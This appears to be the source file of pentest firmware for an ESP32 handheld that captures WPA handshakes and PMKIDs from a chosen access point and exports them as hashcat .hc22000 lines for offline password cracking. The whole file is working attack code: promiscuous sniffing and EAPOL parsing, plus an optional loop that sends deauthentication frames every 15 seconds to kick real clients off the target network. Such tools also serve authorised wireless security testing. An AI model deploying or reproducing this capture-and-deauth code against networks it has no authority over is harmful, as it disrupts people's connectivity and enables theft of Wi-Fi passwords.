// WiFi handshake/PMKID capture for the phone page Crack tab.
//
// This is the phone-page counterpart of the on-device
// `WiFi -> Target Atks -> Capture Handshake` flow (wifi_atks.cpp): a
// targeted promiscuous capture that keeps the EAPOL/PMKID material in
// RAM instead of driving the TFT and writing a pcap. The page converts
// it to a hashcat .hc22000 line (or does it here, see crackExportJson)
// and hands real cracking off to hashcat on a PC.
//
// Deauth is strictly opt-in (off unless the page sends `deauth on`):
// it kicks real clients off the target AP to force a handshake, so it
// must never be a silent default. One radio owner at a time: starting
// stops the detector, and detector/tool starts call crackStop().
#ifndef LITE_VERSION
#include "crack_capture.h"

#include "core/menu_snapshot.h"
#include "core/serial_json.h"
#include "core/tool_stream.h"
#include "core/wifi/webInterface.h"
#include "core/wifi/wifi_common.h"
#include "modules/detector/detector.h"
#include "wifi_atks.h"

#include <WiFi.h>
#include <esp_wifi.h>
#include <freertos/FreeRTOS.h>
#include <freertos/task.h>
#include <nvs_flash.h>
#include <string.h>

namespace {

// Capture callback runs in the WiFi driver context: a spinlock (not a
// mutex) guards the state so it can never block behind a lower-priority
// task. JSON snapshots copy the state out and do String work unlocked.
portMUX_TYPE crackMux = portMUX_INITIALIZER_UNLOCKED;

struct CrackState {
    bool running;
    uint8_t bssid[6];
    char ssid[33];
    uint8_t channel;
    bool deauth;
    uint32_t beacons;
    uint32_t dataFrames; // all data frames from the target (EAPOL or not)
    uint32_t eapol;
    uint32_t deauthSent;
    bool m1;
    bool m2;
    bool pmkid;
    uint8_t anonce[32];
    uint8_t snonce[32];
    uint8_t mic[16];
    uint8_t pmkidVal[16];
    uint8_t eapolBuf[256];
    uint16_t eapolLen;
    uint8_t apMac[6];
    uint8_t staMac[6];
};

CrackState crackState = {};
TaskHandle_t crackTask = nullptr;
volatile bool crackRun = false;       // capture task should keep going
volatile bool crackOwnsRadio = false; // we started promiscuous and must stop it

CrackState snapshot() {
    CrackState s;
    portENTER_CRITICAL(&crackMux);
    s = crackState;
    portEXIT_CRITICAL(&crackMux);
    return s;
}

String hexLower(const uint8_t *p, size_t n) {
    static const char *H = "0123456789abcdef";
    String s;
    s.reserve(n * 2);
    for (size_t i = 0; i < n; i++) {
        s += H[p[i] >> 4];
        s += H[p[i] & 0x0F];
    }
    return s;
}

String macColon(const uint8_t *p) {
    char b[18];
    snprintf(b, sizeof(b), "%02X:%02X:%02X:%02X:%02X:%02X", p[0], p[1], p[2], p[3], p[4], p[5]);
    return String(b);
}

// 802.11 data header is 24 bytes, +2 only for QoS data frames: the QoS bit
// is bit 3 of the subtype. (Checking f[0] & 0x0F alone matches both 0x08
// and 0x88, so non-QoS EAPOL was being parsed 2 bytes off.)
int qosOffset(const uint8_t *f) { return ((f[0] >> 4) & 0x08) ? 2 : 0; }

// Same EAPOL classification as sniffer.cpp/tool_stream.cpp: message
// number from the Key Information field.
int eapolMsgNum(const uint8_t *f, uint16_t len) {
    int qos = qosOffset(f);
    int keyInfoOff = 24 + qos + 8 + 4 + 1;
    if (len < keyInfoOff + 2) return -1;
    uint16_t keyInfo = (uint16_t)((f[keyInfoOff] << 8) | f[keyInfoOff + 1]);
    bool install = keyInfo & (1 << 6);
    bool ack = keyInfo & (1 << 7);
    bool mic = keyInfo & (1 << 8);
    bool secure = keyInfo & (1 << 9);
    if (ack && !mic && !install) return 1;
    if (!ack && mic && !install && !secure) return 2;
    if (ack && mic && install) return 3;
    if (!ack && mic && !install && secure) return 4;
    return -1;
}

String ssidFromBeacon(const uint8_t *f, uint16_t len) {
    if (len < 36) return "";
    int off = 36;
    while (off + 1 < len) {
        uint8_t tag = f[off], tagLen = f[off + 1];
        if (off + 2 + tagLen > len) break;
        if (tag == 0x00) {
            String s;
            for (int i = 0; i < tagLen && i < 32; i++) {
                char c = (char)f[off + 2 + i];
                s += (c >= 32 && c <= 126) ? c : '_';
            }
            return s;
        }
        off += 2 + tagLen;
    }
    return "";
}

// Promiscuous callback: only the target AP's traffic is kept. Stores at
// most one M1 (ANonce + PMKID) and one M2 (SNonce/MIC/EAPOL) -- exactly
// what a .hc22000 line needs.
void crackRxCb(void *buf, wifi_promiscuous_pkt_type_t type) {
    if (!buf || !crackRun) return;
    const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
    const uint8_t *f = pkt->payload;
    uint16_t len = pkt->rx_ctrl.sig_len;
    if (len < 24) return;

    uint8_t ftype = (f[0] & 0x0C) >> 2;
    uint8_t subtype = (f[0] & 0xF0) >> 4;
    const uint8_t *a1 = f + 4, *a2 = f + 10, *a3 = f + 16;

    // Target is fixed for the whole capture (written before crackRun).
    const uint8_t *target = crackState.bssid;
    bool matches = !memcmp(a1, target, 6) || !memcmp(a2, target, 6) || !memcmp(a3, target, 6);

    if (ftype == 0 && subtype == 8) { // beacon
        if (!matches) return;
        String ssid = ssidFromBeacon(f, len);
        portENTER_CRITICAL(&crackMux);
        crackState.beacons++;
        if (ssid.length() && crackState.ssid[0] == '\0') {
            strncpy(crackState.ssid, ssid.c_str(), sizeof(crackState.ssid) - 1);
            crackState.ssid[sizeof(crackState.ssid) - 1] = '\0';
        }
        portEXIT_CRITICAL(&crackMux);
        return;
    }
    if (ftype != 2 || !matches) return;

    // Count every data frame from the target, EAPOL or not. beacons>0 with
    // dataFrames==0 means no 2.4 GHz client traffic on this AP (clients are
    // on 5 GHz, which this radio can't hear, or there are none) -- so no
    // handshake can ever appear, however many deauths are sent.
    portENTER_CRITICAL(&crackMux);
    crackState.dataFrames++;
    portEXIT_CRITICAL(&crackMux);

    int qos = qosOffset(f);
    if (len < 24 + qos + 8) return;
    const uint8_t *llc = f + 24 + qos;
    // SNAP header: AA AA 03 00 00 00, then the EAPOL ethertype 88:8E.
    if (!(llc[0] == 0xAA && llc[1] == 0xAA && llc[2] == 0x03 && llc[3] == 0x00 &&
          llc[4] == 0x00 && llc[5] == 0x00 && llc[6] == 0x88 && llc[7] == 0x8E))
        return;
    const uint8_t *eapol = llc + 8;
    uint16_t eapolBody = (uint16_t)((eapol[2] << 8) | eapol[3]);
    size_t frameOff = (size_t)(eapol - f);
    if (frameOff + 4 + eapolBody > len) return;
    const uint8_t *key = eapol + 4;
    if (frameOff + 4 + 95 > len) return;

    int msg = eapolMsgNum(f, len);
    if (msg != 1 && msg != 2) return;

    bool toDs = f[1] & 0x01, fromDs = f[1] & 0x02;
    const uint8_t *ap, *sta;
    if (fromDs && !toDs) {
        ap = a2;
        sta = a1;
    } else if (!fromDs && toDs) {
        ap = a1;
        sta = a2;
    } else {
        ap = a3;
        sta = a2;
    }

    portENTER_CRITICAL(&crackMux);
    crackState.eapol++;
    if (msg == 1 && !crackState.m1) {
        memcpy(crackState.anonce, key + 13, 32);
        memcpy(crackState.apMac, ap, 6);
        memcpy(crackState.staMac, sta, 6);
        crackState.m1 = true;
        // PMKID KDE in M1 key data (vendor-specific 00:0F:AC type 4).
        uint16_t kdLen = (uint16_t)((key[93] << 8) | key[94]);
        size_t have = (size_t)eapolBody > 95 ? (size_t)eapolBody - 95 : 0;
        if (kdLen > have) kdLen = (uint16_t)have;
        const uint8_t *kd = key + 95;
        size_t i = 0;
        while (i + 2 <= kdLen) {
            uint8_t t = kd[i], l = kd[i + 1];
            if (i + 2 + l > kdLen) break;
            if (t == 0xDD && l >= 20 && kd[i + 2] == 0x00 && kd[i + 3] == 0x0F &&
                kd[i + 4] == 0xAC && kd[i + 5] == 0x04) {
                memcpy(crackState.pmkidVal, kd + i + 6, 16);
                crackState.pmkid = true;
                break;
            }
            i += 2 + l;
        }
    } else if (msg == 2 && !crackState.m2) {
        size_t cp = 4 + (size_t)eapolBody;
        if (cp > sizeof(crackState.eapolBuf)) cp = sizeof(crackState.eapolBuf);
        memcpy(crackState.eapolBuf, eapol, cp);
        // The MIC field is overlaid with zeros for MIC/PTK verification
        // (same as wifi_recover.cpp before hashing the EAPOL frame).
        if (cp >= 97) memset(crackState.eapolBuf + 81, 0, 16);
        crackState.eapolLen = (uint16_t)cp;
        memcpy(crackState.snonce, key + 13, 32);
        memcpy(crackState.mic, key + 77, 16);
        memcpy(crackState.apMac, ap, 6);
        memcpy(crackState.staMac, sta, 6);
        crackState.m2 = true;
    }
    portEXIT_CRITICAL(&crackMux);
}

// Full radio bring-up, same shape as tool_stream's startWifiPromiscuous
// (the panel owns the radio, so WebUI/AP come down first).
bool wifiBringUp(bool promiscuous, wifi_promiscuous_cb_t cb, bool apsta, String &err) {
    cleanlyStopWebUiForWiFiFeature();
    if (WiFi.getMode() != WIFI_MODE_NULL) wifiDisconnect();
    ensureWifiPlatform();
    nvs_flash_init();
    wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
    esp_err_t e = esp_wifi_init(&cfg);
    if (e != ESP_OK && e != ESP_ERR_WIFI_INIT_STATE) {
        err = "wifi init failed";
        return false;
    }
    esp_wifi_set_storage(WIFI_STORAGE_RAM);
    esp_wifi_set_mode(apsta ? WIFI_MODE_APSTA : WIFI_MODE_STA);
    e = esp_wifi_start();
    if (e != ESP_OK && e != ESP_ERR_WIFI_INIT_STATE) {
        err = "wifi start failed";
        return false;
    }
    if (!promiscuous) return true;
    wifi_promiscuous_filter_t filt = {};
    filt.filter_mask = WIFI_PROMIS_FILTER_MASK_ALL;
    esp_wifi_set_promiscuous_filter(&filt);
    esp_wifi_set_promiscuous_rx_cb(cb);
    if (esp_wifi_set_promiscuous(true) != ESP_OK) {
        err = "promiscuous start failed";
        return false;
    }
    return true;
}

const char *authName(wifi_auth_mode_t m) {
    switch (m) {
        case WIFI_AUTH_OPEN: return "open";
        case WIFI_AUTH_WEP: return "wep";
        case WIFI_AUTH_WPA_PSK: return "wpa";
        case WIFI_AUTH_WPA2_PSK: return "wpa2";
        case WIFI_AUTH_WPA_WPA2_PSK: return "wpa/wpa2";
        case WIFI_AUTH_WPA2_ENTERPRISE: return "wpa2-ent";
        case WIFI_AUTH_WPA3_PSK: return "wpa3";
        case WIFI_AUTH_WPA2_WPA3_PSK: return "wpa2/wpa3";
        default: return "unknown";
    }
}

String hashFromState(const CrackState &s) {
    String essid = hexLower((const uint8_t *)s.ssid, strlen(s.ssid));
    // 98 = shortest EAPOL-Key frame hashcat's 22000 parser accepts as WPA*02.
    if (s.m1 && s.m2 && s.eapolLen >= 98) {
        // WPA*02*MIC*MAC_AP*MAC_STA*ESSID*ANONCE*EAPOL*MESSAGEPAIR
        return "WPA*02*" + hexLower(s.mic, 16) + "*" + hexLower(s.apMac, 6) + "*" +
               hexLower(s.staMac, 6) + "*" + essid + "*" + hexLower(s.anonce, 32) + "*" +
               hexLower(s.eapolBuf, s.eapolLen) + "*02";
    }
    if (s.pmkid) {
        // WPA*01*PMKID*MAC_AP*MAC_STA*ESSID*
        return "WPA*01*" + hexLower(s.pmkidVal, 16) + "*" + hexLower(s.apMac, 6) + "*" +
               hexLower(s.staMac, 6) + "*" + essid + "*";
    }
    return "";
}

String exportName(const CrackState &s) {
    String safe;
    for (size_t i = 0; i < strlen(s.ssid) && i < 32; i++) {
        char c = s.ssid[i];
        safe += ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') ||
                 c == '-' || c == '_' || c == '.')
                    ? c
                    : '_';
    }
    if (!safe.length()) safe = "HIDDEN";
    return "HS_" + hexLower(s.apMac, 6) + "_" + safe + ".hc22000";
}

// Shared field body for `crack status` and the unsolicited capture event.
String statusBody(const CrackState &s) {
    String j;
    j += ",\"running\":" + String(s.running ? "true" : "false");
    j += ",\"bssid\":" + jsonStr(macColon(s.bssid));
    j += ",\"ssid\":" + jsonStr(String(s.ssid));
    j += ",\"channel\":" + String((int)s.channel);
    j += ",\"deauth\":" + String(s.deauth ? "true" : "false");
    j += ",\"beacons\":" + String((unsigned)s.beacons);
    j += ",\"data\":" + String((unsigned)s.dataFrames);
    j += ",\"eapol\":" + String((unsigned)s.eapol);
    j += ",\"m1\":" + String(s.m1 ? "true" : "false");
    j += ",\"m2\":" + String(s.m2 ? "true" : "false");
    j += ",\"pmkid\":" + String(s.pmkid ? "true" : "false");
    j += ",\"handshake\":" + String((s.m1 && s.m2) ? "true" : "false");
    j += ",\"deauthSent\":" + String((unsigned)s.deauthSent);
    j += ",\"hash\":" + jsonStr(hashFromState(s));
    return j;
}

// Capture task: channel is fixed on the target, opt-in deauth bursts every
// 15 s (first one immediately), status event once a second.
void crackTaskFn(void *) {
    uint32_t lastDeauth = millis() - 15000;
    uint32_t lastEvent = 0;
    while (crackRun) {
        // A menu tool launched meanwhile takes the radio over; give it up.
        MenuSnapshot snap = menuSnapshotGet();
        if (!snap.active && snap.runningLabel.length() && snap.runningLabel != "Detector") {
            crackRun = false;
            if (crackOwnsRadio) {
                // Detach our callback and leave promiscuous mode: otherwise a
                // dead capture keeps receiving frames forever (and a tool
                // that never starts its own promiscuous capture is left with
                // our callback). crackStop() cannot be used here - it waits
                // for this task to exit, which would deadlock.
                esp_wifi_set_promiscuous(false);
                esp_wifi_set_promiscuous_rx_cb(nullptr);
                crackOwnsRadio = false;
            }
            portENTER_CRITICAL(&crackMux);
            crackState.running = false;
            crackState.deauth = false;
            portEXIT_CRITICAL(&crackMux);
            break;
        }
        bool deauth;
        uint8_t mac[6], channel;
        portENTER_CRITICAL(&crackMux);
        deauth = crackState.deauth;
        channel = crackState.channel;
        memcpy(mac, crackState.bssid, 6);
        portEXIT_CRITICAL(&crackMux);
        if (deauth && millis() - lastDeauth >= 15000) {
            lastDeauth = millis();
            ap_record.primary = channel;
            memcpy(ap_record.bssid, mac, 6);
            memcpy(targetBssid, mac, 6);
            memcpy(deauth_frame, deauth_frame_default, sizeof(deauth_frame_default));
            wsl_bypasser_send_raw_frame(&ap_record, channel, _default_target);
            for (int i = 0; i < 5; i++) {
                send_raw_frame(deauth_frame, sizeof(deauth_frame_default));
                vTaskDelay(pdMS_TO_TICKS(10));
            }
            portENTER_CRITICAL(&crackMux);
            // send_raw_frame() transmits each frame 3 times (retry loop).
            crackState.deauthSent += 5 * 3;
            portEXIT_CRITICAL(&crackMux);
        }
        if (millis() - lastEvent >= 1000) {
            lastEvent = millis();
            serialJsonPrintln(crackEventJson());
        }
        vTaskDelay(pdMS_TO_TICKS(50));
    }
    crackTask = nullptr;
    vTaskDelete(nullptr);
}

} // namespace

String crackScanJson() {
    if (crackRun) return "{\"ok\":false,\"cmd\":\"crack.scan\",\"error\":\"capture running\"}";
    if (toolPanelArmed())
        return "{\"ok\":false,\"cmd\":\"crack.scan\",\"error\":" +
               jsonStr("tool panel active: " + toolPanelName() + " (tool stop first)") + "}";
    MenuSnapshot snap = menuSnapshotGet();
    if (!snap.active && snap.runningLabel.length() && snap.runningLabel != "Detector")
        return "{\"ok\":false,\"cmd\":\"crack.scan\",\"error\":" +
               jsonStr("tool running: " + snap.runningLabel + " (back/home first)") + "}";
    if (DetectorEngine::instance().running()) DetectorEngine::instance().stop();
    String err;
    if (!wifiBringUp(false, nullptr, false, err))
        return "{\"ok\":false,\"cmd\":\"crack.scan\",\"error\":" + jsonStr(err) + "}";
    int n = WiFi.scanNetworks();
    if (n < 0) n = 0;
    String j = "{\"ok\":true,\"cmd\":\"crack.scan\",\"count\":" + String(n) + ",\"aps\":[";
    for (int i = 0; i < n; i++) {
        if (i) j += ",";
        j += "{\"ssid\":" + jsonStr(WiFi.SSID(i));
        j += ",\"bssid\":" + jsonStr(macColon(WiFi.BSSID(i)));
        j += ",\"rssi\":" + String((int)WiFi.RSSI(i));
        j += ",\"channel\":" + String((int)WiFi.channel(i));
        j += ",\"auth\":" + jsonStr(authName((wifi_auth_mode_t)WiFi.encryptionType(i)));
        j += "}";
    }
    j += "]}";
    WiFi.scanDelete();
    return j;
}

// Public wrapper (wifiBringUp itself is in this file's anonymous namespace):
// lets other modules — tool_stream's signal panel — bring WiFi up in STA for
// WiFi.scanNetworks() without the low-level internals.
bool wifiStaBringUp(String &err) { return wifiBringUp(false, nullptr, false, err); }

bool crackStart(
    const String &bssid, const String &ssid, int channel, bool deauth, String &err
) {
    uint8_t mac[6];
    if (sscanf(
            bssid.c_str(), "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx", &mac[0], &mac[1], &mac[2],
            &mac[3], &mac[4], &mac[5]
        ) != 6) {
        err = "bssid AA:BB:CC:DD:EE:FF";
        return false;
    }
    if (channel < 1 || channel > 196) {
        err = "channel 1..196";
        return false;
    }
    if (crackRun) crackStop();
    MenuSnapshot snap = menuSnapshotGet();
    if (!snap.active && snap.runningLabel.length() && snap.runningLabel != "Detector") {
        err = "tool running: " + snap.runningLabel + " (back/home first)";
        return false;
    }
    if (toolPanelArmed()) {
        err = "tool panel active: " + toolPanelName() + " (tool stop first)";
        return false;
    }
    if (DetectorEngine::instance().running()) DetectorEngine::instance().stop();
    if (!wifiBringUp(true, crackRxCb, true, err)) return false;
    esp_wifi_set_channel((uint8_t)channel, WIFI_SECOND_CHAN_NONE);

    CrackState fresh = {};
    memcpy(fresh.bssid, mac, 6);
    if (ssid.length()) {
        strncpy(fresh.ssid, ssid.c_str(), sizeof(fresh.ssid) - 1);
        fresh.ssid[sizeof(fresh.ssid) - 1] = '\0';
    }
    fresh.channel = (uint8_t)channel;
    fresh.deauth = deauth;
    fresh.running = true;
    portENTER_CRITICAL(&crackMux);
    crackState = fresh;
    portEXIT_CRITICAL(&crackMux);

    crackRun = true;
    crackOwnsRadio = true;
    if (xTaskCreatePinnedToCore(
            crackTaskFn, "crack", 6144, nullptr, 1, &crackTask, 1
        ) != pdPASS) {
        crackTask = nullptr;
        crackRun = false;
        crackOwnsRadio = false;
        esp_wifi_set_promiscuous(false);
        esp_wifi_set_promiscuous_rx_cb(nullptr);
        esp_wifi_stop();
        err = "capture task create failed";
        return false;
    }
    return true;
}

void crackStop() {
    if (!crackOwnsRadio && !crackRun) return;
    crackRun = false;
    for (int i = 0; i < 100 && crackTask; i++) vTaskDelay(pdMS_TO_TICKS(10));
    if (crackOwnsRadio) {
        esp_wifi_set_promiscuous(false);
        esp_wifi_set_promiscuous_rx_cb(nullptr);
        esp_wifi_stop();
        wifiDisconnect();
        crackOwnsRadio = false;
    }
    portENTER_CRITICAL(&crackMux);
    crackState.running = false;
    crackState.deauth = false;
    portEXIT_CRITICAL(&crackMux);
}

bool crackRunning() { return crackRun; }

void crackDeauthSet(bool on) {
    portENTER_CRITICAL(&crackMux);
    crackState.deauth = on;
    portEXIT_CRITICAL(&crackMux);
}

String crackStatusJson() {
    CrackState s = snapshot();
    return "{\"ok\":true,\"cmd\":\"crack.status\"" + statusBody(s) + "}";
}

String crackEventJson() {
    CrackState s = snapshot();
    return "{\"ev\":\"crack\"" + statusBody(s) + "}";
}

String crackExportJson() {
    CrackState s = snapshot();
    String hash = hashFromState(s);
    if (!hash.length())
        return "{\"ok\":false,\"cmd\":\"crack.export\",\"error\":\"nothing captured\"}";
    return "{\"ok\":true,\"cmd\":\"crack.export\",\"filename\":" + jsonStr(exportName(s)) +
           ",\"hash\":" + jsonStr(hash) + "}";
}

#endif // !LITE_VERSION
